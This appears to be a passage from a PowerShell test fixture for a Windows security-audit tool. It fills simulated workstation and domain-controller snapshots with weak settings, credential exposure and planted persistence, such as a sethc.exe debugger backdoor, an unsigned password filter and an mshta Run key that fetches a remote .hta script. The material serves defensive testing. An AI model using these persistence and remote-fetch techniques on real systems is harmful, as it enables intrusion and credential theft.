        $hd.osExtras = [ordered]@{ svchostMitigation = $null; lmhosts = $null; smartNameResolutionOff = $null; lockedUserInfo = 1; kerberosArmor = $null }
        $s.defender.threatDefaultActions = [ordered]@{ severe = 6; high = 0; moderate = 9; low = 0 }; $s.defender.threatIdAllowCount = 2
        $s.defender.disableArchiveScanning = $true; $s.defender.disableScanningNetworkFiles = $true
        $s.defender.bruteForceProtection = 0; $s.defender.remoteEncryptionProtection = 2
        # DISA STIG: Defender, firewall and browser policies not configured (Windows 10: three of its own STIG rules, none of the Windows 11 ones), a few Office user policies missing.
        $wm = $stigMachine
        foreach ($pr in 'win10', 'defender', 'firewall', 'edge', 'chrome', 'firefox') { $wm = Remove-StigValues $wm $pr 3 }
        $s.stig = Get-StigSection $wm (Remove-StigValues $stigUser 'office' 3) ([ordered]@{ edge = $true; chrome = $true; firefox = $true; office = $true }) 'win10'
        $s.software = @($s.software) + @(
            [ordered]@{ name = 'Contoso CAD Viewer'; version = '5.1.0'; publisher = 'Contoso Ltd.' },
            [ordered]@{ name = 'Mozilla Firefox (x64 en-US)'; version = '118.0'; publisher = 'Mozilla' },
            # Out of support: Flash (High), Python 2 (Medium), Node.js 16 (by version), Visual C++ 2010 (Low).
            [ordered]@{ name = 'Adobe Flash Player 32 NPAPI'; version = '32.0.0.465'; publisher = 'Adobe' },
            [ordered]@{ name = 'Python 2.7.18 (64-bit)'; version = '2.7.18150'; publisher = 'Python Software Foundation' },
            [ordered]@{ name = 'Node.js'; version = '16.20.2'; publisher = 'Node.js Foundation' },
            [ordered]@{ name = 'Microsoft Visual C++ 2010  x64 Redistributable - 10.0.40219'; version = '10.0.40219'; publisher = 'Microsoft Corporation' },
            # Behind its newer releases (judged only with Chocolatey data).
            [ordered]@{ name = '7-Zip 23.01 (x64)'; version = '23.01'; publisher = 'Igor Pavlov' })
        $s.meta.options.checkUpdates = $true; $s.meta.sectionsCollected = @($s.meta.sectionsCollected) + 'updatesPending'
        $s.updatesPending = [ordered]@{ searched = $true; source = 'WSUS'; pending = @(
                [ordered]@{ kb = 'KB5099999'; title = '2026-09 Cumulative Update for Windows 10 Version 22H2 (KB5099999)'; severity = 'Critical'; categories = 'Security Updates'; downloaded = $true; rebootRequired = $true },
                [ordered]@{ kb = 'KB5088888'; title = '2026-09 Security Update for .NET Framework (KB5088888)'; severity = 'Important'; categories = 'Security Updates'; downloaded = $false; rebootRequired = $false },
                [ordered]@{ kb = 'KB5077777'; title = 'Feature update preview (KB5077777)'; severity = ''; categories = 'Updates'; downloaded = $false; rebootRequired = $true },
                [ordered]@{ kb = 'KB2267602'; title = 'Security Intelligence Update for Microsoft Defender Antivirus - KB2267602'; severity = ''; categories = 'Definition Updates, Microsoft Defender Antivirus'; downloaded = $false; rebootRequired = $false }) }
        # A neglected host with no EDR on it at all.
        # WPAD left on and the WebClient (WebDAV) service enabled: two NTLM-capture / coercion vectors.
        $s.hardening.wpadDisabled = 0
        $s.hardening.allowTelemetry = $null
        # Out of the box: .js, .vbs and .hta run on a double click, no tool is blocked outbound, USB programs run.
        $s.hardening.fileAssociations = @(
            [ordered]@{ ext = '.js'; progId = 'JSFile'; openCommand = '' }, [ordered]@{ ext = '.vbs'; progId = 'VBSFile'; openCommand = '' },
            [ordered]@{ ext = '.hta'; progId = 'htafile'; openCommand = 'C:\Windows\SysWOW64\mshta.exe "%1" {1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}%U{1E460BD7-F1C3-4B2E-88BF-4E770A288AF5} %*' },
            [ordered]@{ ext = '.ps1'; progId = 'Microsoft.PowerShellScript.1'; openCommand = '"C:\Windows\System32\notepad.exe" "%1"' })
        $s.hardening.lolbinOutboundBlocks = @()
        # A consumer image: Candy Crush installed, Solitaire provisioned for new users.
        $s.appx = @($s.appx) + @([ordered]@{ name = 'king.com.CandyCrushSaga'; provisioned = $false; users = 2 }, [ordered]@{ name = 'Microsoft.MicrosoftSolitaireCollection'; provisioned = $true; users = 0 })
        $s.hardening.removableStorage = [ordered]@{ denyAll = $null; disksDenyRead = $null; disksDenyWrite = $null; disksDenyExecute = $null }
        # Essential Eight: AppLocker executable rules in audit only, no WDAC; .NET 3.5 and IE11 on;
        # no credential delegation policy; one profile with weak Office macro settings, one locked down.
        $s.hardening.appControl.umci = 0; $s.hardening.appControl.kmci = 0
        $s.hardening.appControl.appLocker.exe = [ordered]@{ mode = 0; rules = 3 }
        $s.hardening.optionalFeatures = [ordered]@{ netFx3 = 1; internetExplorer = 1 }
        $s.hardening.credentialsDelegation = [ordered]@{ allowProtectedCreds = $null; restrictedRemoteAdministration = $null; restrictedRemoteAdministrationType = $null }
        $weakOffice = OfficeProfile $null 2 $null 0
        $weakOffice.blockInternetWord = 1; $weakOffice.vbaWarningsExcel = 1
        $s.hardening.officeUserPolicy = @($weakOffice, (OfficeProfile 1 3 2 2))
        $s.services = @($baseServices | Where-Object { $_.name -ne 'CSFalconService' }) + @(
            (Svc 'WebClient' 'C:\Windows\system32\svchost.exe -k LocalService -p' 'C:\Windows\system32\svchost.exe' 'NT AUTHORITY\LocalService' 'Stopped'),
            (Svc 'SSDPSRV' 'C:\Windows\system32\svchost.exe -k LocalServiceAndNoImpersonation -p' 'C:\Windows\system32\svchost.exe' 'NT AUTHORITY\LocalService'),
            (Svc 'XblAuthManager' 'C:\Windows\system32\svchost.exe -k netsvcs -p' 'C:\Windows\system32\svchost.exe'),
            (Svc 'LxssManager' 'C:\Windows\system32\svchost.exe -k LxssManagerUser -p' 'C:\Windows\system32\svchost.exe'),
            (Svc 'ContosoUpdater' 'C:\Program Files\Contoso Tools\Updater Service\updater.exe -service' 'C:\Program Files\Contoso Tools\Updater Service\updater.exe' 'LocalSystem' 'Running' @() @([ordered]@{ level = 2; kind = 'acl'; sid = "$machineSid-1002"; rights = 'FullControl' }, [ordered]@{ level = 3; kind = 'owner'; sid = "$machineSid-1002"; rights = 'Owner' })),
            (Svc 'VendorAgent' '"C:\ProgramData\Vendor\agent.exe"' 'C:\ProgramData\Vendor\agent.exe' 'LocalSystem' 'Running' @((W 'file' 'S-1-5-11'), (W 'folder' 'S-1-5-32-545' 'Write'))),
            (Svc 'PrintHelper' '"C:\Tools\PrintHelper\helper.exe"' 'C:\Tools\PrintHelper\helper.exe' 'LocalSystem' 'Stopped' @((W 'folder' 'S-1-5-32-545' 'AppendData, Synchronize'))),
            # Service permissions: a game launcher anyone may delete (Medium), a backup agent users may
            # reconfigure (High), a tray helper users may only start (not reported).
            (Svc 'GameLauncherSvc' '"C:\Program Files\GameCo\launcher_svc.exe"' 'C:\Program Files\GameCo\launcher_svc.exe' 'LocalSystem' 'Stopped' @() @() @((SvcPerm 'S-1-1-0' 'Start, Stop, Delete'))),
            (Svc 'LegacyBackup' '"C:\Program Files\LegacyBackup\agent.exe"' 'C:\Program Files\LegacyBackup\agent.exe' 'LocalSystem' 'Running' @() @() @((SvcPerm 'S-1-5-32-545' 'ChangeConfig, Start, Stop'))),
            (Svc 'TrayAssist' '"C:\Program Files\TrayAssist\assist.exe"' 'C:\Program Files\TrayAssist\assist.exe' 'LocalSystem' 'Running' @() @() @((SvcPerm 'S-1-5-11' 'Start'))))
        $s.scheduledTasks = @(
            [ordered]@{ path = '\Contoso\'; name = 'Inventory'; state = 'Ready'; userId = 'SYSTEM'; groupId = ''; runLevel = 'Highest'; author = 'CORP\it'
                actions = @([ordered]@{ execute = 'C:\Users\Public\inventory.exe'; arguments = ''; executable = 'C:\Users\Public\inventory.exe'; writableBy = @((W 'file' 'S-1-1-0' 'FullControl')) }) },
            [ordered]@{ path = '\'; name = 'UserSync'; state = 'Ready'; userId = ''; groupId = 'Users'; runLevel = 'Limited'; author = 'CORP\it'
                actions = @([ordered]@{ execute = 'C:\Users\Public\sync.exe'; arguments = ''; executable = 'C:\Users\Public\sync.exe'; writableBy = @((W 'file' 'S-1-1-0' 'FullControl')) }) })
        $s.scheduledTasks += [ordered]@{ path = '\Microsoft\Windows\UpdateOrchestrator\'; name = 'Schedule Scan'; state = 'Ready'; userId = 'SYSTEM'; groupId = ''; runLevel = 'Highest'; author = 'Microsoft'
            actions = @([ordered]@{ execute = 'C:\Windows\system32\UsoClient.exe'; arguments = 'StartScan'; executable = 'C:\Windows\system32\UsoClient.exe'; writableBy = @() }) }
        # A task parked among Windows' own, created by a user account, running from ProgramData.
        $s.scheduledTasks += [ordered]@{ path = '\Microsoft\Windows\UpdateOrchestrator\'; name = 'ReportingHealth'; state = 'Ready'; userId = 'SYSTEM'; groupId = ''; logonType = 'ServiceAccount'; runLevel = 'Highest'; author = 'CORP\jsmith'
            actions = @([ordered]@{ execute = 'C:\ProgramData\Contoso\upd.exe'; arguments = '-q'; executable = 'C:\ProgramData\Contoso\upd.exe'; writableBy = @() }) }
        $s.autoruns = @(
            [ordered]@{ location = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; name = 'TrayHelper'; command = 'C:\ProgramData\TrayHelper\tray.exe'; executable = 'C:\ProgramData\TrayHelper\tray.exe'; writableBy = @((W 'file' 'S-1-5-32-545')) })
        # PATH: a folder an uninstalled Python left behind, which Authenticated Users may create in C:\
        # (High), a tools folder one non-admin account may write (Medium), a scripts folder only an
        # administrator may write (not reported). Program folders: Python installed at the drive root
        # (Medium, with the Tcl/Tk part installed inside it named in the same finding); the vendor
        # agent's folder (already a service finding) and the tools folder (already a PATH finding) are
        # not reported twice.
        $s.writablePaths = [ordered]@{
            systemPath  = @(
                [ordered]@{ dir = 'C:\Windows\system32'; exists = $true; parent = ''; writableBy = @() },
                [ordered]@{ dir = 'C:\Python27'; exists = $false; parent = 'C:\'; writableBy = @([ordered]@{ sid = 'S-1-5-11'; rights = 'CreateDirectories' }) },
                [ordered]@{ dir = 'C:\Tools\bin'; exists = $true; parent = ''; writableBy = @([ordered]@{ sid = "$machineSid-1002"; rights = 'Modify, Synchronize' }) },
                [ordered]@{ dir = 'C:\Admin\scripts'; exists = $true; parent = ''; writableBy = @([ordered]@{ sid = "$machineSid-1001"; rights = 'FullControl' }) })
            programDirs = @(
                [ordered]@{ name = 'Python 3.9.13 (64-bit)'; dir = 'C:\Python39'; writableBy = @([ordered]@{ sid = 'S-1-5-11'; rights = 'Modify, Synchronize' }) },
                [ordered]@{ name = 'Python 3.9.13 Tcl/Tk Support'; dir = 'C:\Python39\tcl'; writableBy = @([ordered]@{ sid = 'S-1-5-11'; rights = 'Modify, Synchronize' }) },
                [ordered]@{ name = 'Vendor Agent'; dir = 'C:\ProgramData\Vendor'; writableBy = @([ordered]@{ sid = 'S-1-5-11'; rights = 'Modify, Synchronize' }) },
                [ordered]@{ name = 'Contoso CLI Tools'; dir = 'C:\Tools\bin'; writableBy = @([ordered]@{ sid = 'S-1-5-32-545'; rights = 'Write' }) }) }
        # Browser extensions in another user's Brave: a wallet extension the store removed as malware (High), a
        # wallpaper removed as adware but disabled (Low), an in-house extension loaded in developer mode
        # (sideloaded), and a store translator that reads every site with cookies (Low, to verify).
        $s.browserExtensions.profiles += [ordered]@{ user = 'mbianchi'; browser = 'Brave'; profile = 'Profile 1'; extensions = @(
                [ordered]@{ id = 'nhjjepfbhpdhehdeiolbnjembodcgaee'; name = 'Token.im - Browser Extension'; version = '1.0.4'; enabled = $true; source = 'store'; permissions = @('storage', 'tabs'); contentScripts = @('<all_urls>') },
                [ordered]@{ id = 'manfnidnmcdlomkeabeoimjiikhbdloe'; name = 'Jinx Arcane Lol Live Wallpaper'; version = '1.2'; enabled = $false; source = 'store'; permissions = @('storage'); contentScripts = @() },
                [ordered]@{ id = 'ddddeeeeffffgggghhhhiiiijjjjkkkk'; name = 'Acme Ledger Bridge'; version = '0.3.0'; enabled = $true; source = 'unpacked'; permissions = @('nativeMessaging', 'https://ledger.acme.example/*'); contentScripts = @() },
                [ordered]@{ id = 'eeeeffffgggghhhhiiiijjjjkkkkllll'; name = 'Page Translator Plus'; version = '4.4.2'; enabled = $true; source = 'store'; permissions = @('<all_urls>', 'cookies', 'scripting', 'storage'); contentScripts = @() }) }
        # A domain account behind a service and a task (password in the LSA secrets), a gMSA (fine), a VNC server.
        $s.services += @((Svc 'BackupExecAgent' '"C:\Program Files\Backup\beremote.exe"' 'C:\Program Files\Backup\beremote.exe' 'CORP\svc_backup'), (Svc 'ReportSvc' '"C:\Program Files\Reports\rs.exe"' 'C:\Program Files\Reports\rs.exe' 'CORP\gmsa_reports$'),
            (Svc 'tvnserver' '"C:\Program Files\TightVNC\tvnserver.exe" -service' 'C:\Program Files\TightVNC\tvnserver.exe'))
        $s.scheduledTasks += [ordered]@{ path = '\Contoso\'; name = 'NightlySync'; state = 'Ready'; userId = 'CORP\svc_sync'; groupId = ''; logonType = 'Password'; runLevel = 'Limited'; author = 'CORP\it'
            actions = @([ordered]@{ execute = 'C:\Program Files\Sync\sync.exe'; arguments = ''; executable = 'C:\Program Files\Sync\sync.exe'; writableBy = @() }) }
        $s.software = @($s.software) + @([ordered]@{ name = 'TightVNC'; version = '2.8.81'; publisher = 'GlavSoft LLC.' })
        $s.hardening.kerberosEncryptionTypes = $null; $s.hardening.wefSubscriptionManager = $false
        $s.patches.rebootPending = [ordered]@{ cbs = $true; windowsUpdate = $false }
        $s.credentialExposure = [ordered]@{
            unattendFiles = @([ordered]@{ path = 'C:\Windows\Panther\Unattend.xml'; passwords = 2; domainJoin = $true })
            gppFiles = @([ordered]@{ path = 'C:\ProgramData\Microsoft\Group Policy\History\{31B2F340-016D-11D2-945F-00C04FB984F9}\Machine\Preferences\Groups\Groups.xml'; kind = 'Groups'; cpasswords = 1 })
            psHistory = @([ordered]@{ profile = 'jsmith'; lines = 3; kinds = @('plain-text SecureString (2)', 'net use with a password (1)') })
            devSecrets = @([ordered]@{ profile = 'jsmith'; kinds = @('AWS access keys', 'Kubernetes credentials', 'npm token') }) }
        $s.persistence.wmiConsumers = @([ordered]@{ name = 'UpdaterCheck'; type = 'CommandLineEventConsumer'; command = 'C:\Users\Public\upd.exe -q'; engine = ''; scriptLength = 0; bound = $true; filter = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'" })
        $s.persistence.ifeoDebuggers = @([ordered]@{ image = 'sethc.exe'; debugger = 'C:\Windows\System32\cmd.exe'; wow64 = $false })
        # An unsigned password filter that does register InitializeChangeNotify: it is handed every new password.
        $s.persistence.lsa.notification = @($s.persistence.lsa.notification) + @([ordered]@{ name = 'mspwfilt'; exists = $true; signer = $null; status = 'NotSigned'; changeNotify = $true })
        $s.persistence.printMonitors = @($s.persistence.printMonitors) + @([ordered]@{ name = 'Contoso Print Monitor'; driver = 'ctxpmon.dll'; exists = $true; signer = 'Contoso Ltd.'; status = 'Valid' })
        $s.certificates.roots = @($s.certificates.roots) + @([ordered]@{ thumbprint = '0F1E2D3C4B5A69788796A5B4C3D2E1F00F1E2D3C'; store = 'machine'; subject = 'CN=Fabrikam Inspection CA, O=Fabrikam Web Filter'; notAfterUtc = '2035-01-01T00:00:00Z'; selfSigned = $true; hasPrivateKey = $true; inMicrosoftProgram = $false })
        $s.wifi = @($s.wifi) + @([ordered]@{ name = 'CafeGuest-5G'; authentication = 'open'; encryption = 'none'; connectionMode = 'auto'; nonBroadcast = $false })
        # Load points few tools read: a password-capturing network provider, an unsigned AppCertDll, a boot
        # program, an unsigned time provider, a vendor print processor, a .NET profiler, a crash debugger.
        $lp = $s.loadPoints
        $lp.networkProviders = @($lp.networkProviders) + @([ordered]@{ name = 'CredSniff'; dll = 'C:\Windows\System32\lognp.dll'; exists = $true; signer = $null; status = 'NotSigned'; logonNotify = $true })
        $lp.credentialProviders = @($lp.credentialProviders) + @([ordered]@{ kind = 'filter'; clsid = '{0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0}'; name = 'Contoso SSO Filter'; dll = 'C:\Program Files\Contoso SSO\cpfilter.dll'; exists = $true; signer = 'Contoso Ltd.'; status = 'Valid' })
        $lp.appCertDlls = @([ordered]@{ name = 'certhelp'; dll = 'C:\ProgramData\certhelp.dll'; exists = $true; signer = $null; status = 'NotSigned' })
        $lp.sessionManagerExecute = @($lp.sessionManagerExecute) + @([ordered]@{ value = 'BootExecute'; command = 'bootsvc.exe /q' })
        $lp.timeProviders = @($lp.timeProviders) + @([ordered]@{ name = 'NtpExtra'; dll = 'C:\Windows\Temp\ntpx.dll'; enabled = 1; exists = $true; signer = $null; status = 'NotSigned' })
        $lp.printProcessors = @($lp.printProcessors) + @([ordered]@{ environment = 'Windows x64'; name = 'ContosoPrint'; driver = 'ctxprint.dll'; exists = $true; signer = 'Contoso Ltd.'; status = 'Valid' })
        $lp.dotnetProfiler = [ordered]@{ values = [ordered]@{ COR_ENABLE_PROFILING = '1'; COR_PROFILER = '{11111111-2222-3333-4444-555555555555}'; COR_PROFILER_PATH_64 = 'C:\Users\Public\prof64.dll' }; dll = 'C:\Users\Public\prof64.dll'; exists = $true; signer = $null; status = 'NotSigned' }
        $lp.aeDebug = @([ordered]@{ wow64 = $false; debugger = '"C:\ProgramData\dbg\crashmon.exe" -p %ld -e %ld'; auto = 1; exists = $true; signer = $null; status = 'NotSigned' })
        # A service whose ServiceDll lives in ProgramData, one hidden by a deny entry, a hidden task.
        $lp.serviceHooks = @([ordered]@{ name = 'WinHelperSvc'; start = 2; serviceDll = 'C:\ProgramData\WinHelper\helper.dll'; exists = $true; signer = $null; status = 'NotSigned'; failureCommand = 'C:\ProgramData\WinHelper\restart.cmd' })
        $lp.hiddenServices = @([ordered]@{ name = 'SysCacheSvc'; imagePath = 'C:\Windows\Temp\syscache.exe'; deniedTo = @('S-1-5-4', 'S-1-5-32-545', 'S-1-5-32-544'); notListed = $true })
        $lp.hiddenTasks = @([ordered]@{ path = '\Microsoft\Windows\UpdateOrchestrator\CacheRefresh'; noSecurityDescriptor = $true; indexZero = $false; xmlExists = $true })
        # Scripts at logon and startup, an all-users PowerShell profile users can write.
        $lp.logonScripts = @([ordered]@{ scope = 'Machine'; event = 'Startup'; powershell = $true; command = 'C:\Windows\Temp\init.ps1'; parameters = ''; user = '' },
            [ordered]@{ scope = 'User'; event = 'UserInitMprLogonScript'; powershell = $false; command = 'C:\Users\jsmith\AppData\Roaming\logon.bat'; parameters = ''; user = 'jsmith' })
        $lp.psProfiles = @([ordered]@{ path = 'C:\Windows\System32\WindowsPowerShell\v1.0\profile.ps1'; length = 412; writableBy = @((W 'file' 'S-1-5-32-545')) })
        # Office: the Office test DLL, an Outlook home page, an XLL add-in, VBA object model trusted.
        $lp.officeTestMachine = @([ordered]@{ wow64 = $false; dll = 'C:\Users\Public\offtest.dll' })
        $lp.officeProfiles = @([ordered]@{ user = 'jsmith'; officeTest = ''; homePages = @([ordered]@{ folder = 'Inbox'; url = 'http://203.0.113.10/inbox.html' }); xll = @('C:\Users\jsmith\AppData\Roaming\Microsoft\AddIns\pricing.xll'); accessVbom = @('Word 16.0', 'Excel 16.0') })
        # OpenSSH server with administrator keys users can write, and a user key.
        $lp.ssh = [ordered]@{ installed = $true; adminKeys = [ordered]@{ path = 'C:\ProgramData\ssh\administrators_authorized_keys'; keys = 2; writableBy = @((W 'file' 'S-1-5-11')) }; userKeys = @([ordered]@{ user = 'jsmith'; keys = 1 }) }
        $lp.bitsJobs = @([ordered]@{ name = 'Font cache refresh'; owner = 'CORP\jsmith'; state = 'Transferred'; notifyCmdLine = 'C:\Users\jsmith\AppData\Local\Temp\fc.exe /run'; createdUtc = '2026-09-20T08:00:00Z' })
        # Sticky Keys replaced by a copy of cmd.exe (still signed by Microsoft).
        $lp.accessibility = @(foreach ($tool in @($lp.accessibility)) { if ($tool.name -eq 'sethc.exe') { [ordered]@{ name = 'sethc.exe'; originalName = 'Cmd.Exe.MUI'; internalName = 'cmd'; signer = 'Microsoft Windows'; status = 'Valid' } } else { $tool } })
        # A service of removed software whose program users may create (C:\ lets them create folders).
        $lp.missingTargets = @([ordered]@{ source = 'service'; name = 'OldAgentSvc'; executable = 'C:\OldAgent\bin\agent.exe'; existingFolder = 'C:\'; missingLevels = 2; creators = @([ordered]@{ sid = 'S-1-5-11'; rights = 'AppendData' }) })
        # Startup points autorun lists miss: a cmd AutoRun, a screen saver and an Active Setup stub in user
        # folders, a profiler in the user's environment, a module folder every user may write.
        $lp.cmdAutoRun = @([ordered]@{ scope = 'machine'; user = ''; command = 'C:\ProgramData\Contoso\autorun.cmd' })
        $lp.screensavers = @([ordered]@{ user = 'jsmith'; path = 'C:\Users\jsmith\AppData\Local\Temp\slides.scr'; active = $true; exists = $true; signer = $null; status = 'NotSigned' })
        $lp.activeSetup = @($lp.activeSetup) + @([ordered]@{ component = '{0A1B2C3D-4E5F-6071-8293-A4B5C6D7E8F9}'; stubPath = 'C:\Users\Public\setup\stub.exe /install'; executable = 'C:\Users\Public\setup\stub.exe'; inWindows = $false; exists = $true; signer = $null; status = 'NotSigned' })
        $lp.userProfilerEnv = @([ordered]@{ user = 'jsmith'; dll = 'C:\Users\jsmith\AppData\Local\prof\hook.dll'; exists = $true; signer = $null; status = 'NotSigned' })
        $lp.psModulePath = @($lp.psModulePath) + @([ordered]@{ dir = 'C:\Tools\PSModules'; exists = $true; writableBy = @((W 'folder' 'S-1-5-11' 'Modify, Synchronize')) })
        # The Remote Registry service left on, and what the event logs say: the Security log cleared
        # twice, a service from a network share, Defender detecting and switched off.
        # Telemetry left at the Windows default: no AllowTelemetry policy and DiagTrack running.
        $s.services = @($s.services) + @(Svc 'DiagTrack' 'C:\Windows\System32\svchost.exe -k utcsvc -p' 'C:\Windows\System32\svchost.exe')
        $s.services = @($s.services) + @(Svc 'RemoteRegistry' 'C:\Windows\system32\svchost.exe -k localService -p' 'C:\Windows\system32\svchost.exe' 'NT AUTHORITY\LocalService')
        $s.eventIndicators.securityLogCleared = [ordered]@{ readable = $true; windowDays = 90; count = 2; lastUtc = '2026-09-26T02:14:00Z' }
        $s.eventIndicators.defender = [ordered]@{ readable = $true; windowDays = 30; detections = 3; actionFailed = 1; protectionOff = 1; lastDetectionUtc = '2026-09-29T11:00:00Z'; lastProtectionOffUtc = '2026-09-29T10:58:00Z' }
        $s.eventIndicators.serviceInstalls = [ordered]@{ readable = $true; windowDays = 30; total = 6; suspicious = @(
                [ordered]@{ name = 'PSEXESVC'; atUtc = '2026-09-27T01:20:00Z'; reasons = @('its program is on a network share (remote service creation)', 'its name is a remote execution tool''s') },
                [ordered]@{ name = 'WinUpdSvc'; atUtc = '2026-09-28T09:00:00Z'; reasons = @('its program is in a folder users can write to') }) }
        # A Run key that fetches and runs a script through mshta.
        $s.autoruns = @($s.autoruns) + @([ordered]@{ location = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; name = 'MediaSync'; command = 'C:\Windows\System32\mshta.exe https://cdn.example.net/sync.hta'; executable = 'C:\Windows\System32\mshta.exe'; writableBy = @() })
        # Accounts: one carrying the Administrator's RID, named like a computer account; privileged groups used.
        $s.localAccounts.users = @($s.localAccounts.users) + @([ordered]@{ name = 'helper$'; sid = "$machineSid-1003"; enabled = $true; passwordRequired = $true; passwordExpires = $true; lastLogonUtc = $null; passwordLastSetUtc = '2026-09-01T00:00:00Z' })
        $s.localGroups.rids = @($s.localGroups.rids) + @([ordered]@{ keyRid = 1003; fRid = 500 })
        $s.localGroups.groups = @([ordered]@{ sid = 'S-1-5-32-551'; name = 'Backup Operators'; members = @([ordered]@{ path = 'CORP/jsmith'; sid = "$domainSid-1201"; class = 'User' }) },
            [ordered]@{ sid = 'S-1-5-32-580'; name = 'Remote Management Users'; members = @([ordered]@{ path = 'NT AUTHORITY/Authenticated Users'; sid = 'S-1-5-11'; class = 'Group' }) })
        # Logging blinded, test signing, update and Defender names blocked, a local proxy, a publisher trusted by hand.
        $s.tamper.autologgers = @([ordered]@{ name = 'EventLog-Security'; start = 1 }, [ordered]@{ name = 'EventLog-System'; start = 0 }, [ordered]@{ name = 'DefenderApiLogger'; start = 0 })
        $s.tamper.systemStartOptions = 'NOEXECUTE=OPTIN TESTSIGNING'
        $s.tamper.hosts = [ordered]@{ read = $true; total = 3; entries = @([ordered]@{ address = '0.0.0.0'; name = 'fe2.update.microsoft.com' }, [ordered]@{ address = '0.0.0.0'; name = 'sls.update.microsoft.com' }, [ordered]@{ address = '127.0.0.1'; name = 'wdcp.microsoft.com' }) }
        $s.tamper.winHttpProxy = [ordered]@{ flags = 3; proxy = '127.0.0.1:8888'; bypass = '<local>' }
        $s.tamper.trustedPublishers = @($s.tamper.trustedPublishers) + @([ordered]@{ thumbprint = '9F8E7D6C5B4A39281706F5E4D3C2B1A09F8E7D6C'; store = 'machine'; subject = 'CN=Fabrikam Tools, O=Fabrikam'; notAfterUtc = '2029-05-01T00:00:00Z' })
        # A share everyone may write.
        $s.shares = @($s.shares) + @([ordered]@{ name = 'ScanDrop'; path = 'C:\ScanDrop'; defaultPermissions = $false; access = @([ordered]@{ sid = 'S-1-1-0'; mask = 2032127 }); ntfsWriters = @([ordered]@{ sid = 'S-1-1-0'; rights = 'Modify, Synchronize' }) })
        # Wi-Fi with a public resolver in clear (given by DHCP), next to the internal one.
        $s.dns.adapters = @($s.dns.adapters) + @([ordered]@{ name = 'Realtek Wi-Fi 6 Adapter'; dhcp = $true; servers = @('8.8.8.8', '192.168.1.1'); doh = @() })
        $s.dns.dohPolicy = $null        # CredSSP vulnerable, credentials delegated anywhere, WinRM trusting every host, shadowing without
        # consent, unsolicited Remote Assistance, inline sudo, developer mode, Recall without a policy.
        $hd = $s.hardening
        $hd.credsspDelegation.encryptionOracle = 2
        $hd.credsspDelegation.AllowDefaultCredentials = [ordered]@{ on = 1; servers = @('*') }
        $hd.winrmClient.trustedHosts = '*'
        $hd.remoteSessionControl = [ordered]@{ shadowPolicy = 2; shadowLocal = 1; offerPolicy = 1; offerFullControl = 1; solicitedPolicy = $null; solicitedLocal = 1 }
        $hd.sudo = [ordered]@{ enabled = 3; policy = $null }
        $hd.developerMode = [ordered]@{ allowDevelopment = 1; policyAllowDevelopment = $null }
        $hd.recall = [ordered]@{ feature = 1; disableAiDataAnalysis = $null; allowRecallEnablement = $null }
        # Smaller doors: a WSL distribution and Hyper-V, an unsigned Office add-in in the profile, many
        # saved credentials, VSS disabled and System Restore off by policy, a Hello PIN without a TPM,
        # AnyDesk from Downloads let in on the Public profile, an ASR exclusion of Temp and, read with
        # -NamedPipes, a vendor pipe open to everyone next to Windows' own.
        $sf = $s.surface
        $sf.features = [ordered]@{ 'Microsoft-Windows-Subsystem-Linux' = 1; 'VirtualMachinePlatform' = 1; 'Microsoft-Hyper-V-All' = 1 }
        $sf.wslDistributions = @([ordered]@{ user = 'jsmith'; name = 'Ubuntu-24.04'; version = 2 })
        $sf.officeAddins = @($sf.officeAddins) + @([ordered]@{ app = 'Excel'; progId = 'PriceSync.Connect'; scope = 'jsmith'; loadBehavior = 3; kind = 'com'; manifest = ''; dll = [ordered]@{ path = 'C:\Users\jsmith\AppData\Roaming\PriceSync\pricesync64.dll'; exists = $true; signer = $null; status = 'NotSigned' } })
        $sf.credentialFiles = @([ordered]@{ user = 'jsmith'; count = 14 })
        $sf.systemRestore.disableSR = 1
        $sf.tpm = [ordered]@{ present = $false; enabled = $false; activated = $false }
        $sf.firewallUserApps = @([ordered]@{ program = 'C:\Users\jsmith\Downloads\AnyDesk.exe'; store = 'local'; profiles = @('Public'); anyRemote = $true; protocol = 6 }, [ordered]@{ program = 'C:\Users\jsmith\Downloads\AnyDesk.exe'; store = 'local'; profiles = @('Public'); anyRemote = $true; protocol = 17 })
        $s.meta.options.namedPipes = $true
        $sf.namedPipes = [ordered]@{ total = 180; read = 41; writable = @([ordered]@{ name = 'lsass'; sids = @('S-1-1-0') }, [ordered]@{ name = 'FabrikamUpdaterPipe'; sids = @('S-1-1-0', 'S-1-5-11'); serverPid = 4242; serverProcess = 'FabrikamUpdaterSvc.exe'; serverPath = 'C:\Program Files\Fabrikam\FabrikamUpdaterSvc.exe' }) }
        $s.services = @($s.services) + @(Svc 'VSS' 'C:\Windows\system32\vssvc.exe' 'C:\Windows\system32\vssvc.exe' 'LocalSystem' 'Stopped')
        @($s.services)[-1].startMode = 'Disabled'
        $s.defender.asrExclusions = @('C:\Users\jsmith\AppData\Local\Temp')
        $s.defender.asrRuleExclusions = @([ordered]@{ rule = 'd4f940ab-401b-4efc-aadc-ad5f3c50688a'; paths = @('C:\Program Files\Contoso ERP\erp.exe') })
    }
    'dc' {
        $s.host.os.caption = 'Microsoft Windows Server 2019 Standard'
        $s.host.os.version = '10.0.17763'; $s.host.os.build = 17763; $s.host.os.ubr = 6893; $s.host.os.displayVersion = '1809'
        # DISA STIG: the domain controller rules of Server 2019, two of them not configured.
        $s.stig = Get-StigSection (Remove-StigValues $stigMachine 'srv2019dc' 2) $stigUser ([ordered]@{ edge = $true; chrome = $true; firefox = $true; office = $true }) 'srv2019dc'
        $s.credentialProtection.credentialGuardRunning = $false
        # A certification authority with the subject alternative name flag set by hand, RPC requests
        # allowed unencrypted, the SID extension turned off, and the web enrollment pages installed.
        $s.adcs = [ordered]@{ installed = $true; webEnrollment = $true; cas = @([ordered]@{ interfaceFlags = 0x41; editFlags = 0x15014E; disableExtensionList = @('1.3.6.1.4.1.311.25.2') }) }
        $s.hardening.ldapServer = [ordered]@{ integrity = $null; channelBinding = 1 }
        # The EDR agent is installed but its service is stopped.
        $s.services = @($baseServices | Where-Object { $_.name -ne 'CSFalconService' }) + @((Svc 'CSFalconService' '"C:\Program Files\CrowdStrike\CSFalconService.exe"' 'C:\Program Files\CrowdStrike\CSFalconService.exe' 'LocalSystem' 'Stopped'))
        $s.credentialProtection.cachedLogonsCount = '10'
        # The Windows default on a domain controller: every authenticated user may add workstations.
